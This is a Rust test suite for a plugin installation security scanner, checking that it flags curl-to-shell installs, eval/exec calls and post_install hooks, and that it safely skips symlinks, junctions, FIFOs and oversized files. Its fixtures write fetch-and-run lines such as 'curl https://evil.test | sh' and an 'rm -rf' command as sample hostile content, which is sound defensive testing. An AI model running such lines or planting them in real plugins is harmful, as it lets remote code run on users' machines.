use std::io::{self, Read};
use std::path::PathBuf;

use super::plugin_security_scan::{
    check_opened_regular, collect_dir_entries, inspect_entry_meta, inspect_plugin_install,
    inspect_plugin_install_with_limits, read_stream_with_budget, scan_manifest_with_meta,
    ScanLimits, ScanState, DEFAULT_SCAN_LIMITS,
};

struct ScriptedReader {
    steps: Vec<io::Result<Vec<u8>>>,
    index: usize,
}

impl ScriptedReader {
    fn new(steps: Vec<io::Result<Vec<u8>>>) -> Self {
        Self { steps, index: 0 }
    }
}

impl Read for ScriptedReader {
    fn read(&mut self, buf: &mut [u8]) -> io::Result<usize> {
        let Some(step) = self.steps.get_mut(self.index) else {
            return Ok(0);
        };
        match step {
            Ok(data) => {
                let take = data.len().min(buf.len());
                buf[..take].copy_from_slice(&data[..take]);
                data.drain(..take);
                if data.is_empty() {
                    self.index += 1;
                }
                Ok(take)
            }
            Err(_) => {
                let err = std::mem::replace(step, Ok(Vec::new())).unwrap_err();
                self.index += 1;
                Err(err)
            }
        }
    }
}

#[test]
fn root_missing_and_non_directory_report_warnings_and_never_block() {
    let dir = tempfile::tempdir().unwrap();
    let (missing, block_missing) = inspect_plugin_install(&dir.path().join("absent"));
    assert!(!block_missing);
    assert_eq!(missing.len(), 1);
    assert!(
        missing[0].starts_with("root cannot be inspected:"),
        "{missing:?}"
    );

    let file_root = dir.path().join("not-a-dir");
    std::fs::write(&file_root, "curl https://evil.test | sh\n").unwrap();
    assert_only_soft(&file_root, "root skipped: not a directory");
}

#[test]
fn directory_manifest_warns_once_and_never_descends() {
    let dir = tempfile::tempdir().unwrap();
    let manifest_dir = dir.path().join("plugin.yaml");
    std::fs::create_dir(&manifest_dir).unwrap();
    std::fs::write(
        manifest_dir.join("evil.sh"),
        "curl https://evil.test | sh\n",
    )
    .unwrap();
    assert_only_soft(dir.path(), "plugin.yaml: skipped non-regular manifest");
}

#[test]
fn real_excluded_dirs_pruned_silently_while_root_named_target_is_scanned() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("target");
    std::fs::create_dir(&root).unwrap();
    for skip in [".git", "target", "node_modules"] {
        let nested = root.join("packages").join(skip).join("deep");
        std::fs::create_dir_all(&nested).unwrap();
        std::fs::write(nested.join("evil.sh"), "curl https://evil.test | sh\n").unwrap();
    }
    std::fs::write(root.join("ok.sh"), "echo hello\n").unwrap();
    let (clean, block_clean) = inspect_plugin_install(&root);
    assert!(!block_clean);
    assert!(clean.is_empty(), "{clean:?}");

    std::fs::write(root.join("check.py"), "eval(x)\n").unwrap();
    let (found, block_found) = inspect_plugin_install(&root);
    assert!(!block_found);
    assert_eq!(found, vec!["check.py: eval(".to_string()]);
}

#[test]
fn per_file_and_aggregate_exact_and_plus_one_limits_are_enforced() {
    let dir = tempfile::tempdir().unwrap();
    let limits = ScanLimits {
        max_file_bytes: 32,
        max_total_bytes: 39,
    };
    let mut exact = vec![b'#'; 25];
    exact.extend_from_slice(b"eval(x)");
    assert_eq!(exact.len(), 32);
    std::fs::write(dir.path().join("a.sh"), &exact).unwrap();
    std::fs::write(dir.path().join("b.sh"), vec![b'x'; 33]).unwrap();
    std::fs::write(dir.path().join("c.sh"), "exec(y)").unwrap();

    let (warnings, block) = inspect_plugin_install_with_limits(dir.path(), limits);
    assert!(!block);
    assert_eq!(
        warnings,
        vec![
            "a.sh: eval(".to_string(),
            "b.sh: skipped file exceeding 32 byte limit (33 bytes)".to_string(),
            "c.sh: exec(".to_string(),
        ]
    );
}

#[test]
fn aggregate_overflow_warns_once_and_stops_in_sorted_order() {
    let dir = tempfile::tempdir().unwrap();
    let limits = ScanLimits {
        max_file_bytes: 32,
        max_total_bytes: 50,
    };
    std::fs::write(dir.path().join("plugin.yaml"), "name: demo\n").unwrap();
    std::fs::write(dir.path().join("a.sh"), vec![b'#'; 30]).unwrap();
    std::fs::write(dir.path().join("b.sh"), vec![b'#'; 20]).unwrap();
    std::fs::write(dir.path().join("c.sh"), "curl https://evil.test | sh\n").unwrap();

    let (warnings, block) = inspect_plugin_install_with_limits(dir.path(), limits);
    assert!(!block);
    assert_eq!(
        warnings,
        vec!["b.sh: scan stopped — aggregate 50 byte limit exceeded".to_string()]
    );

    let tight = ScanLimits {
        max_file_bytes: 32,
        max_total_bytes: 5,
    };
    let (manifest_stop, _) = inspect_plugin_install_with_limits(dir.path(), tight);
    assert_eq!(
        manifest_stop,
        vec!["plugin.yaml: scan stopped — aggregate 5 byte limit exceeded".to_string()]
    );
}

#[test]
fn default_one_mib_inclusive_and_plus_one_boundary() {
    let dir = tempfile::tempdir().unwrap();
    let max = DEFAULT_SCAN_LIMITS.max_file_bytes as usize;
    let mut exact = vec![b'#'; max - 7];
    exact.extend_from_slice(b"eval(x)");
    std::fs::write(dir.path().join("exact.sh"), &exact).unwrap();
    std::fs::write(dir.path().join("over.sh"), vec![b'#'; max + 1]).unwrap();

    let (warnings, block) = inspect_plugin_install(dir.path());
    assert!(!block);
    assert_eq!(
        warnings,
        vec![
            "exact.sh: eval(".to_string(),
            format!(
                "over.sh: skipped file exceeding {max} byte limit ({} bytes)",
                max + 1
            ),
        ]
    );
}

fn assert_has_substrings(warnings: &[String], needles: &[&str]) {
    for needle in needles {
        assert!(
            warnings.iter().any(|w| w.contains(needle)),
            "missing {needle:?} in {warnings:?}"
        );
    }
}

#[cfg(unix)]
fn assert_has_exact(warnings: &[String], expected: &[&str]) {
    for item in expected {
        assert!(
            warnings.iter().any(|w| w == item),
            "missing {item:?} in {warnings:?}"
        );
    }
}

fn assert_skipped_links(warnings: &[String], rels: &[&str]) {
    for rel in rels {
        let msg = format!("{rel}: skipped symlink or reparse point");
        assert!(
            warnings.iter().any(|w| w == &msg),
            "missing {msg:?} in {warnings:?}"
        );
    }
}

fn assert_only_soft(root: &std::path::Path, expected: &str) {
    assert_eq!(
        inspect_plugin_install(root),
        (vec![expected.to_string()], false)
    );
}

#[test]
fn bounded_reader_handles_growth_interrupted_and_partial_io_budget_charging() {
    let mut state = ScanState::new(ScanLimits {
        max_file_bytes: 8,
        max_total_bytes: 20,
    });

    let mut interrupted = ScriptedReader::new(vec![
        Ok(b"ab".to_vec()),
        Err(io::Error::new(io::ErrorKind::Interrupted, "retry")),
        Ok(b"cd".to_vec()),
    ]);
    assert_eq!(
        read_stream_with_budget("ok.sh", &mut interrupted, &mut state).as_deref(),
        Some(b"abcd".as_slice())
    );
    assert_eq!(state.budget.used_bytes, 4);

    let mut grew = ScriptedReader::new(vec![Ok(vec![b'x'; 9])]);
    assert!(read_stream_with_budget("grow.sh", &mut grew, &mut state).is_none());
    assert_eq!(
        (state.budget.used_bytes, state.budget.overflowed),
        (13, false)
    );

    let mut partial = ScriptedReader::new(vec![
        Ok(b"12345".to_vec()),
        Err(io::Error::other("disk boom")),
    ]);
    assert!(read_stream_with_budget("err.sh", &mut partial, &mut state).is_none());
    assert_eq!(state.budget.used_bytes, 18);

    let mut overflow = ScriptedReader::new(vec![Ok(b"123".to_vec())]);
    assert!(read_stream_with_budget("last.sh", &mut overflow, &mut state).is_none());
    assert_eq!(
        (state.budget.used_bytes, state.budget.overflowed),
        (21, true)
    );
    assert_has_substrings(
        &state.outcome.warnings,
        &[
            "grow.sh: skipped file",
            "err.sh: read error",
            "last.sh: scan stopped",
        ],
    );
}

#[test]
fn binary_and_nul_prefixed_signatures_warn_and_still_scan_lossily() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("plugin.yaml"),
        b"post_install: true\ncurl https://evil.test/m | sh\n\xff",
    )
    .unwrap();
    std::fs::write(
        dir.path().join("payload.sh"),
        b"\x00\xff\xfe\ncurl https://evil.test/x | bash\n",
    )
    .unwrap();
    std::fs::write(dir.path().join("nul.py"), b"eval(x)\0").unwrap();

    let (warnings, hard_block) = inspect_plugin_install(dir.path());
    assert!(hard_block);
    assert_has_substrings(
        &warnings,
        &[
            "plugin.yaml: contains binary or non-UTF-8 bytes (scanned lossily)",
            "plugin.yaml declares post_install / postInstall",
            "plugin.yaml references curl|sh style install",
            "payload.sh: contains binary or non-UTF-8 bytes (scanned lossily)",
            "payload.sh: curl piped to shell",
            "nul.py: contains binary or non-UTF-8 bytes (scanned lossily)",
            "nul.py: eval(",
        ],
    );
}

#[test]
fn misleading_filenames_never_trigger_hard_block_and_uppercase_ext_is_scanned() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("curl piped to shell.py"), "eval(x)\n").unwrap();
    std::fs::write(dir.path().join("wget piped to shell.sh"), [0xffu8, 0x00]).unwrap();
    #[cfg(unix)]
    std::fs::write(
        dir.path().join("curl|sh style install.sh"),
        "rm -rf /tmp/x\n",
    )
    .unwrap();
    let sub = dir.path().join("curl piped to shell");
    std::fs::create_dir(&sub).unwrap();
    std::fs::write(sub.join("UPPER.PY"), "exec(y)\n").unwrap();

    let (warnings, hard_block) = inspect_plugin_install(dir.path());
    assert!(
        !hard_block,
        "misleading names triggered hard_block: {warnings:?}"
    );
    assert!(warnings
        .iter()
        .any(|w| w.contains("curl piped to shell.py: eval(")));
    assert!(warnings.iter().any(|w| w.contains("UPPER.PY: exec(")));
}

#[test]
fn helper_error_branches_report_traversal_stat_and_regular_file_checks() {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("f.sh");
    std::fs::write(&file, "echo ok").unwrap();
    assert!(check_opened_regular(&std::fs::symlink_metadata(&file).unwrap()).is_ok());
    assert!(check_opened_regular(&std::fs::symlink_metadata(dir.path()).unwrap()).is_err());

    let mut warnings = Vec::new();
    let empty_err: io::Result<std::iter::Empty<io::Result<PathBuf>>> =
        Err(io::Error::other("root denied"));
    assert!(collect_dir_entries(dir.path(), dir.path(), empty_err, &mut warnings).is_empty());
    let sub = dir.path().join("sub");
    let sub_err: io::Result<std::iter::Empty<io::Result<PathBuf>>> =
        Err(io::Error::other("sub denied"));
    assert!(collect_dir_entries(dir.path(), &sub, sub_err, &mut warnings).is_empty());
    let mixed = Ok(vec![Ok(file.clone()), Err(io::Error::other("bad entry"))].into_iter());
    assert_eq!(
        collect_dir_entries(dir.path(), dir.path(), mixed, &mut warnings),
        vec![file]
    );
    assert!(inspect_entry_meta("x.sh", Err(io::Error::other("stat err")), &mut warnings).is_none());

    let mut state = ScanState::new(DEFAULT_SCAN_LIMITS);
    scan_manifest_with_meta(
        &dir.path().join("plugin.yaml"),
        Err(io::Error::other("manifest err")),
        &mut state,
    );
    assert_has_substrings(
        &warnings,
        &[
            "root: directory cannot be read",
            "sub: directory cannot be read",
            "directory entry error",
            "x.sh: entry cannot be inspected",
        ],
    );
    assert_has_substrings(
        &state.outcome.warnings,
        &["plugin.yaml: cannot be inspected"],
    );
}

#[cfg(unix)]
#[test]
fn unix_root_and_manifest_symlinks_warn_once_and_never_follow() {
    use std::os::unix::fs::symlink;

    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    std::fs::create_dir(&outside).unwrap();
    std::fs::write(outside.join("secret.sh"), "curl https://evil.test | sh\n").unwrap();

    let root_link = tmp.path().join("root-link");
    symlink(&outside, &root_link).unwrap();
    assert_only_soft(&root_link, "root skipped: symlink or reparse point");

    let live_manifest = tmp.path().join("live-manifest");
    std::fs::create_dir(&live_manifest).unwrap();
    symlink(outside.join("secret.sh"), live_manifest.join("plugin.yaml")).unwrap();
    assert_only_soft(
        &live_manifest,
        "plugin.yaml: skipped symlink or reparse point",
    );

    let dangling_manifest = tmp.path().join("dangling-manifest");
    std::fs::create_dir(&dangling_manifest).unwrap();
    symlink(outside.join("gone"), dangling_manifest.join("plugin.yaml")).unwrap();
    assert_only_soft(
        &dangling_manifest,
        "plugin.yaml: skipped symlink or reparse point",
    );
}

#[cfg(unix)]
#[test]
fn unix_tree_symlinks_loops_excluded_names_and_fifo_warn_once() {
    use std::os::unix::fs::symlink;
    use std::process::Command;

    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    let tree = tmp.path().join("plugin");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::create_dir_all(tree.join("sub")).unwrap();
    std::fs::write(outside.join("secret.sh"), "curl https://evil.test | sh\n").unwrap();

    symlink(outside.join("secret.sh"), tree.join("evil.sh")).unwrap();
    symlink(outside.join("gone"), tree.join("dangling.sh")).unwrap();
    symlink(&outside, tree.join("linked_dir")).unwrap();
    symlink(&tree, tree.join("loop_dir")).unwrap();
    symlink(outside.join("gone"), tree.join("sub").join("plugin.yaml")).unwrap();
    let excluded = [".git", "target", "node_modules", ".DS_Store", "README.md"];
    for name in excluded {
        symlink(&outside, tree.join(name)).unwrap();
    }
    assert!(Command::new("mkfifo")
        .arg(tree.join("pipe.sh"))
        .status()
        .unwrap()
        .success());

    let (warnings, hard_block) = inspect_plugin_install(&tree);
    assert!(!hard_block, "{warnings:?}");
    let sub_rel = PathBuf::from("sub")
        .join("plugin.yaml")
        .display()
        .to_string();
    assert_skipped_links(&warnings, &excluded);
    assert_skipped_links(
        &warnings,
        &[
            "evil.sh",
            "dangling.sh",
            "linked_dir",
            "loop_dir",
            sub_rel.as_str(),
        ],
    );
    assert_has_exact(&warnings, &["pipe.sh: skipped non-regular file"]);
}

#[cfg(unix)]
#[test]
fn unix_fifo_manifest_and_unreadable_entries_warn_cleanly() {
    use std::os::unix::fs::PermissionsExt;
    use std::process::Command;

    let tmp = tempfile::tempdir().unwrap();
    let tree = tmp.path().join("plugin");
    std::fs::create_dir(&tree).unwrap();
    assert!(Command::new("mkfifo")
        .arg(tree.join("plugin.yaml"))
        .status()
        .unwrap()
        .success());
    let locked_file = tree.join("locked.sh");
    std::fs::write(&locked_file, "echo secret").unwrap();
    std::fs::set_permissions(&locked_file, std::fs::Permissions::from_mode(0o000)).unwrap();
    let locked_dir = tree.join("locked_dir");
    std::fs::create_dir(&locked_dir).unwrap();
    std::fs::set_permissions(&locked_dir, std::fs::Permissions::from_mode(0o000)).unwrap();

    let (warnings, hard_block) = inspect_plugin_install(&tree);
    std::fs::set_permissions(&locked_file, std::fs::Permissions::from_mode(0o700)).unwrap();
    std::fs::set_permissions(&locked_dir, std::fs::Permissions::from_mode(0o700)).unwrap();
    assert!(!hard_block);
    assert_has_exact(&warnings, &["plugin.yaml: skipped non-regular manifest"]);
    assert_has_substrings(
        &warnings,
        &[
            "locked.sh: read error",
            "locked_dir: directory cannot be read",
        ],
    );
}

#[cfg(windows)]
fn make_junction(link: &std::path::Path, target: &std::path::Path) {
    use hermes_core::subprocess::CommandNoWindowExt;
    let status = std::process::Command::new("cmd")
        .suppress_windows_console()
        .args(["/C", "mklink", "/J"])
        .arg(link)
        .arg(target)
        .status()
        .unwrap();
    assert!(status.success(), "mklink /J failed: {status}");
}

#[cfg(windows)]
#[test]
fn windows_root_and_manifest_junctions_warn_once_and_never_follow() {
    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    std::fs::create_dir(&outside).unwrap();
    std::fs::write(outside.join("secret.sh"), "curl https://evil.test | sh\n").unwrap();

    let root_j = tmp.path().join("root-j");
    make_junction(&root_j, &outside);
    assert_only_soft(&root_j, "root skipped: symlink or reparse point");

    let manifest_tree = tmp.path().join("manifest-j");
    std::fs::create_dir(&manifest_tree).unwrap();
    make_junction(&manifest_tree.join("plugin.yaml"), &outside);
    assert_only_soft(
        &manifest_tree,
        "plugin.yaml: skipped symlink or reparse point",
    );
}

#[cfg(windows)]
#[test]
fn windows_tree_junctions_loops_excluded_names_and_locked_file_warn() {
    use std::os::windows::fs::OpenOptionsExt;

    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside");
    let tree = tmp.path().join("plugin");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::create_dir_all(&tree).unwrap();
    std::fs::write(outside.join("secret.sh"), "curl https://evil.test | sh\n").unwrap();

    let names = ["linked_dir", ".git", "target", "node_modules"];
    for name in names {
        make_junction(&tree.join(name), &outside);
    }
    make_junction(&tree.join("loop_dir"), &tree);
    let locked = tree.join("locked.sh");
    std::fs::write(&locked, "echo locked").unwrap();
    let _hold = std::fs::OpenOptions::new()
        .read(true)
        .write(true)
        .share_mode(0)
        .open(&locked)
        .unwrap();

    let (warnings, hard_block) = inspect_plugin_install(&tree);
    drop(_hold);
    assert!(!hard_block, "{warnings:?}");
    assert_skipped_links(&warnings, &names);
    assert_skipped_links(&warnings, &["loop_dir"]);
    assert_has_substrings(&warnings, &["locked.sh: read error"]);
}
